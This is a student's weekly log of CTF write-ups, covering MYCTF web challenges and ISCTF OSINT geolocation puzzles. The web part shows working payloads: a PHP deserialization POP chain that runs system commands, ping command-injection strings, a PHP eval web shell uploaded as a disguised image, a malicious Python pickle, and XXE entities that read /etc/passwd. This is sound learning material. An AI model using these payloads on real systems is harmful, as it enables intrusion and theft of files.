# week4

------

## 本周学习

MYCTF，ISCTF题目

------

## 下周预计

完成myctf，青岑题库

------

## 内容分享

### MYCTF     WEB

#### where_is_dollar

打开容器是一段php代码

```
<?php

class sndn
{
    public $router="XiaoBei";

    public function __destruct()
    {
        $this->router->forge();
    }
}


class kysd
{
    public $figure="QiuMoyun";
    public $text="I don't understand";

    public function __call($name, $arguments)
    {
        $clean = str_replace('heaven', '', $this->figure);
        $task = unserialize(serialize(unserialize($clean)));
        $monster = $task->stage;
        $monster->invoke();
        return 'done';
    }

    public function __toString()
    {
        return $this->text;
    }
}


class xxdw
{
    public $part="LiuChunhe";
    private $person="Jingming";

    public function __wakeup()
    {
        if (stripos($this->part, 'admin') === false) {
            die('invalid token');
        }
    }

    public function __get($name)
    {
        if ($name === 'stage') {
            return $this->person;
        }

        return null;
    }
}


class mjh
{
    public $player;
    public $body;

    public function invoke()
    {
        if (is_object($this->player)) {
            $func = trim($this->player);
            $func('', $this->body);
        }
    }
}


if (isset($_POST['data'])) {
    unserialize($_POST['data']);
} else {
    highlight_file(__FILE__);
}
```

可以发现是一段pop链，这道题的入口在最后的``` unserialize($_POST['data']);```这里，也就是说，在hackbar的post请求里发的是data=......再看这条链，它的起点是sndn的__destruct()，它执行时把router放进kysd，当forge不存在时进入下一轮的 _call(),来到kysd，这里的figure是序列化字符串，str_replace('heaven','')是拆词清洗，目的是用heaven把system隔开来进行绕过，之后再是`unserialize(serialize(unserialize()))`做两遍解析，第一次时得到xxdw实例来触发 _wakeup,然后再第二次解析得到新实例，再次触发 _wakeup（中间有一个“规范”序列化文本），（作用是规范化一次，魔术方法两次），然后再$task->stage来触发 _get，接着就来到了xxdw这里前面提到的 _wakeup感觉有点门禁的意思，要求part里含有admin，然后就是get这里return $this->person;把值交给调用者，来到mjh这里对象是player，trim（$player)触发了 _toString得到函数名再用`$func('', $this->body)` 动态调用（wq，咋恁长，感觉要力竭了awa）

简化一下，逻辑就是`unserialize` 创建对象 → 对象销毁时触发魔术方法 → 每环都由“方法不存在，属性不存在，类型是对象”的弱条件驱动 → 最终把“字符串→函数名→代码”三段数据汇到 `create_function`。

```
sndn::__destruct → kysd::__call → xxdw::__get → mjh::invoke → kysd::__toString → 函数执行。
```

清楚逻辑后开始构建payload，但这里有个细节就是$func('', $this->body)，可以发现第一参数是空字符串被写死，所以这里用`create_function('', $body)`来把第二参数当函数体，构造payload

```
O:4:"sndn":1:{s:6:"router";O:4:"kysd":2:{s:6:"figure";s:202:"O:4:"xxdw":2:{s:4:"part";s:5:"adheavenmin";s:12:"\0xxdw\0person";O:3:"mjh":2:{s:6:"player";O:4:"kysd":2:{s:6:"figure";s:0:"";s:4:"text";s:15:"create_function";}s:4:"body";s:23:"}system('cat /flag');//";}}";s:4:"text";s:0:"";}}
```

转换为url编码

```
data=O%3A4%3A%22sndn%22%3A1%3A%7Bs%3A6%3A%22router%22%3BO%3A4%3A%22kysd%22%3A2%3A%7Bs%3A6%3A%22figure%22%3Bs%3A202%3A%22O%3A4%3A%22xxdw%22%3A2%3A%7Bs%3A4%3A%22part%22%3Bs%3A5%3A%22adheavenmin%22%3Bs%3A12%3A%22%00xxdw%00person%22%3BO%3A3%3A%22mjh%22%3A2%3A%7Bs%3A6%3A%22player%22%3BO%3A4%3A%22kysd%22%3A2%3A%7Bs%3A6%3A%22figure%22%3Bs%3A0%3A%22%22%3Bs%3A4%3A%22text%22%3Bs%3A15%3A%22create_function%22%3B%7Ds%3A4%3A%22body%22%3Bs%3A23%3A%22%7Dsystem%28%27cat%20%2Fflag%27%29%3B%2F%2F%22%3B%7D%7D%22%3Bs%3A4%3A%22text%22%3Bs%3A0%3A%22%22%3B%7D%7D
```

kackbarPOST请求上传获得flag

#### 文件共享终端

打开容器，是一个登录注册页面，题目中表明了需要弱口令，这里进行弱口令爆破，账号层（账号加密码的集束炸弹攻击过于庞大，所以账号层直接在登录端尝试，查看什么时候从用户不存在改为密码错误）

```
administrator        Admin        ADMIN        admin@corp
admin@file           admin@local  admin@company.com  admin@demo
sysadmin             fileadmin    shareadmin   oa_admin
kivvs                kivvs_admin  ctfplus      manager
```

经尝试确定账号manager

密码层直接在bp中用字典爆破获得密码P@ssw0rd，登录进去之后在文件区输入index.php查看源码，源码中表明，flag在flag.php里，访问获得flag

#### dragonball

打开容器，f12查看源码获得提示

```
<!--
  神殿运维备忘（上线前清理）
    · 一星球咒文前段：shen
    · 二星球咒文后段已改走响应头下发，不再写在本文件
    · 咒语 = 前段 + 后段，首尾相接，共 8 个字符
-->
```

得知第一段咒文内容根据第二段提示在f12的网络口强刷新查看获得第二段咒文![image-20261125140610423](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261125140610423.png)

拼接在一起shenron7进入下一关。

这里提示

```
「来者不必通名。把 star=1 供奉在网址里，门自开。」

你此刻站在：/temple/01.php
```

网址后面加上？star=1来到下一关![image-20261125141038973](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261125141038973.png)

这里显示要POST请求，f12网络选中这条右键编辑并重发，把GET改为POST

![image-20261125141143013](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261125141143013.png)

发送后查看响应，来到下一关![image-20261125141409580](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261125141409580.png)

![image-20261125141435654](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261125141435654.png)

这里显示需要请求体bead值为3，直接POST传参![image-20261125141850803](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261125141850803.png)

去下一关

![image-20261125141930387](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261125141930387.png)

这里表明需要改user-agent的值为明月，在f12中改步骤和上面一样（其实bp和hackbar也可以，但懒awa）

下一关![image-20261125142136150](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261125142136150.png)

可以看见要声明来处要改referer，这里用f12不好改，直接用hackbar![image-20261125142439889](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261125142439889.png)

获得flag

#### 连通性自检台

打开容器，啊~是ping测试来了（bushi）优先试一下中奖率最高的“ | ”输入127.0.0.1|ls成功读取到目录内容（天知道我只几个月碰到多少ping测试才发现的管道成功率最高qwq）直接尝试cat找flag发现被拦截了用双引号隔开，最终payload为```127.0.0.1|c""at /f*```获得flag

#### tsukimi_gallery

打开容器是一道上传图片马的文件上传，这里直接启动本地脚本去拿flag（绝对不是本人懒）![image-20261125144840475](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261125144840475.png)

加一下MY就是正确的flag，当然这个只是抢血快一点，现在进行一遍正式的。已知是文件上传图片马，

开一张图片把名字改为**`shell.php.png`**在文件末尾加上```<?php eval($_POST[1]);?>```然后上传（当然也可以传一张正常的图片在bp上拦截改包这里因为有现成的图片马就直接上传了）获得地址```/uploads/shell.php.png```

打开hackbar用POST请求传```data 1=system('cat /flag');```执行后获得flag

#### 小区快递柜的pickle偏好

打开容器，先把所用功能尝试一遍发现能够输入的只有配置串和称呼栏其中能够写入并执行找flag这个动作的只有配置串这个功能，已知他是base64，同时示例

```
gASVIQAAAAAAAACMCGJ1aWx0aW5zlIwDc3RylJOUjAbkvaDlpb2UhZRSlC4=
```

这是Python pickle，同时它的意思是

```
builtins.str("你好")
```

这里有执行功能所以我们构造payload

```
builtins.eval ("__import__('os').popen('cat /flag').read()")
```

编码后是

```
gASVRgAAAAAAAACMCGJ1aWx0aW5zlIwEZXZhbJSTlIwqX19pbXBvcnRfXygnb3MnKS5wb3BlbignY2F0IC9mbGFnJykucmVhZCgplIWUUpQu
```

#### save_nailong

打开容器，查看源码没有什么十分有效的信息，那么再看一眼调试器，在js里读到一个关键信息

```
13 本地验收残留（策划要提前看结局动画，先接了个直通门；上线前删）
```

直接跳转过去发现flag的编码内容

```
 var SAVE_TAG = ['bjFsMG5n', 'X2IzYXN0', 'XzIwMjY='];
```

解码获得flag内容带上格式MYCTF{}获得flag

#### 海棠诗社 · 诗笺夹带

打开容器，发现这是一道xxe（有xml）![image-20261126202612166](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261126202612166.png)

说的很明显会看「file://」字样（似乎是字面上的硬匹配），所以我们省略一个斜杠尝试绕过，输入

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE 诗笺 [
  <!ENTITY xxe SYSTEM "file:/etc/passwd">
]>
<诗笺>
  <题名>&xxe;</题名>
  <落款>怡红公子</落款>
  <句>出浴太真冰作影</句>
  <句>捧心西子玉为魂</句>
</诗笺>
```

获得回显

```
题名：《root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
》
落款：怡红公子
　出浴太真冰作影
　捧心西子玉为魂
```

发现绕过成功这里直接拿flag直接输入

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE 诗笺 [
   <!ENTITY xxe SYSTEM "file:/flag">
]>
<诗笺>
  <题名>&xxe;</题名>
  <落款>怡红公子</落款>
  <句>出浴太真冰作影</句>
  <句>捧心西子玉为魂</句>
</诗笺>
```

获得flag

### ISCTF OSINT

#### blindgl4g

打开容器，根据平台说明在网志后缀加上/robots.txt访问后根据页面内容再改后缀/get_gl4g.php访问这里可以看见源码。里面的黑名单拦截了flag/cat等的关键词，拦截了危险字符，拦截了反斜杠但是它并没有处理语法。同时；可用，？与*的通配符可用，拦了一些关键词但还有像split，sort，cut，rev这些没有拦截，我们就可以依靠这些来构造payload，其实这里有点上面ping的味道，用；隔开cut来找flag，最终的payload为

```
127.0.0.1;cut -c1-200 /f*
```

输入后来到/logs/result.log获得flag

####  矿区遗迹

打开附件，获得两张图片，一份采样记录和一个挖矿记录？

其中的植物采样记录确定了大致的位置

```
类群：石南属（Erica）
种名：部分缺失，残存字样为 `...ensis`

生境：
- 酸性矿水边缘
- 富含金属元素的矿渣堆
- 旧矿区扰动土壤

分布备注：
该类群与伊比利亚半岛西南部的黄铁矿成矿带有关，葡萄牙境内有局部矿区记录。

本记录只能用于缩小调查区域，不能单独确定具体设施。
```

这里有大量的信息，其中最重要的就是备注里的内容，缩小了寻找的范围，最终敲定在伊比利亚半岛西南部的黄铁矿成矿带，葡萄牙境内。同时结合其生境和类群与残缺的种名最终敲定这个植物为安第斯石楠（Erica andevalensis）![image-20261123174534846](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261123174534846.png)

锁定地区后再结合”葡萄牙境内有局部矿区记录“这句话在网页中搜索获得![image-20261123175441922](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261123175441922.png)

结合Mértola市域和废弃，黄铁矿等特点定位置到São Domingos矿区，接着结合csv

```
record_id,stage,rail_position,material,handling
R-01,inbound,upper branch,unprocessed ore,rail delivery to receiving level
R-02,outbound,lower branch,processed ore,gravity discharge to wagons
```

高度不同，且用到了重力，推测这个矿石处理厂在一个有地势差的地方，比如陡坡什么的，现在确定了这里是在São Domingos中的一个有地势差的矿厂，在观察图片

![image-20261123180216271](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261123180216271.png)

![image-20261123180226281](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261123180226281.png)

第一张图符合了记录里提到的重力自流（有明显的固体流动痕迹）第二张图里有烟囱（含有焙烧），同时整体由砖瓦砌成，在网页中搜索发现这种样式的建筑在19世纪，这里整合一下所有信息最终确定是Moitinha Crushing Plant（莫伊蒂尼亚破碎厂）这个就是flag

#### 失落的灯标

打开附件，里面有很明显的提示

```
航标观察记录（残缺转录）

灯光：成组白色闪光
节奏：每组包含两次短暂闪光，间隔规律
周期：约为四分之一分钟
塔体：浅色圆形塔身，下部为砖石结构
海图线索：加勒比海航行记录

部分原始符号与数字已无法辨认。
```

把关键信息提取一下成组白色闪光>航标术语Fl+W，每组包含两次短暂闪光>航标术语Fl（2）约为四分之一分钟>航标术语15s。整合一下就是Fl(2)W 15s。同时还有一个关键信息：浅色圆形塔身，下部为砖石结构，这里结合灯标表得出是round masonry tower，还有加勒比海确定范围，现在整合一下信息，在网页上确定了一个大致的灯塔

![image-20261123191517582](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261123191517582.png)

接着再结合附件图片

![image-20261123191555464](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261123191555464.png)

同时网页上也有小库拉索的灯塔图片

![image-20261123191757922](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261123191757922.png)

可以发现网页上的底部与附件上的图片相似度很高。基本可以确定就是小库拉索灯塔Klein Curaçao｜编号：NGA 16054，将其定位flag内容上传，显示正确

#### 旧厂铭文

打开附件，依旧是有线索提示

```
设备铭文记录（残缺转录）

铭文 A：
`P... S... & CO.`
`BUILDERS`
年份末两位：`79`

铭文 B：
`H. J. B... & CO.`
`BUILDERS`
地点缩写：`S.F.`
年份末两位：`74`

现场记录：
- 可见老式蒸汽动力设备及大型飞轮。
- 建筑内部保留矿石加工设备的安装痕迹。
- 两处铭文来自同一组历史工业档案。

部分字母因锈蚀和照片损坏无法辨认。
```

这里有两段铭文是很值得关注的，上面有BUILDERS加上这是设备铭文推出这个是设备制造者铭牌（厂名/BUILDERS/厂址/年份），同时现场记录中有老式蒸汽动力设备及大型飞轮。可以推测出这是蒸汽驱动时期的建筑，因为有矿石加工设备，大致定向为蒸汽驱动的矿石加工厂，表中还有一个关键的信息就是地址缩写S.F.这是San Francisco的缩写，根据旧金山，蒸汽时期，矿石加工，依据当时的背景可以得知这是19 世纪后期，旧金山是西部矿区重型矿山机械的主要供应地。所以记录里的设备就在美国西部的历史矿区，再查看图片，整体为黑白调式且大概率是记录设备的照片，在网页中搜索得知当时美国 HABS/HAER 测绘摄影的典型特征是黑白调，大画幅这一点与图片高度吻合![image-20261123202737888](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261123202737888.png)

工程设备且有美国历史工程记录（HAER)那么这个设备是有会有官方档案记录的，结合蒸汽时期（18世纪末到19世纪中后期）推测出两个年份分别为1879，1874在网页搜索s.f.等的相关关键词会获得一条关键信息

```
57. INTERIOR VIEW LOOKING NORTHEAST IN THE BOILER ROOM... PRESCOTT SCOTT AND CO. BUILDERS 1879. CAST INTO BOILER FRONT... H.J. BOOTH AND CO. BUILDERS, SF. 1874. - Standard Gold Mill, East of Bodie Creek, Northeast of Bodie, Bodie, Mono County, CA 299
```

这条消息与记录高度吻合，至此也获得全部信息设备名称Standard Gold Mill编号ca 299

这就是flag的内容

#### 北境档案

打开附件从附件中提取了大量信息

```
 北极航运档案（残缺转录）

区域：高纬度北极地区
聚落性质：历史矿业社区
历史状态：采矿活动已停止，聚落逐渐废弃

补充记录：
- 该聚落曾拥有较完整的公共生活设施。
- 聚落名称可能与附近某处显著地形的外观有关。
- 原始地名及部分地理字段缺失。
```

```
facility,record
greenhouse,large communal greenhouse
library,substantial collection
community_facilities,cultural and recreational facilities documented
```

```
period,activity,remark
mid-20th century to late 1990s,coal extraction,large-scale operation; a portion of output was used locally for power generation
```

提取到的信息高纬北极、历史矿业社区、采矿停止后聚落废弃、曾拥有较完整的公共生活设施，名称可能与附近某处显著地形的外观有关，当地有采煤矿的行为，并将部分用于当地发电，有大型公共温室、藏书可观的图书馆、文化娱乐设施，再结合图片长距离沿坡封闭输煤廊道，无雪，碎石，白色多层楼栈桥，定位至北极废弃煤矿聚落，在网页中搜索大型公共温室+高纬北极 / 矿业社区 / 已废弃矿镇获得了一个小镇的名字**Pyramiden**搜索这个小镇发现了大量与附件图片相似的图片![image-20261123212012855](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261123212012855.png)

其中这张与附件图片

![image-20261123212033896](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20261123212033896.png)

完全吻合，最终锁定小镇Pyramiden和所在的峡湾Billefjorden

找到flag内容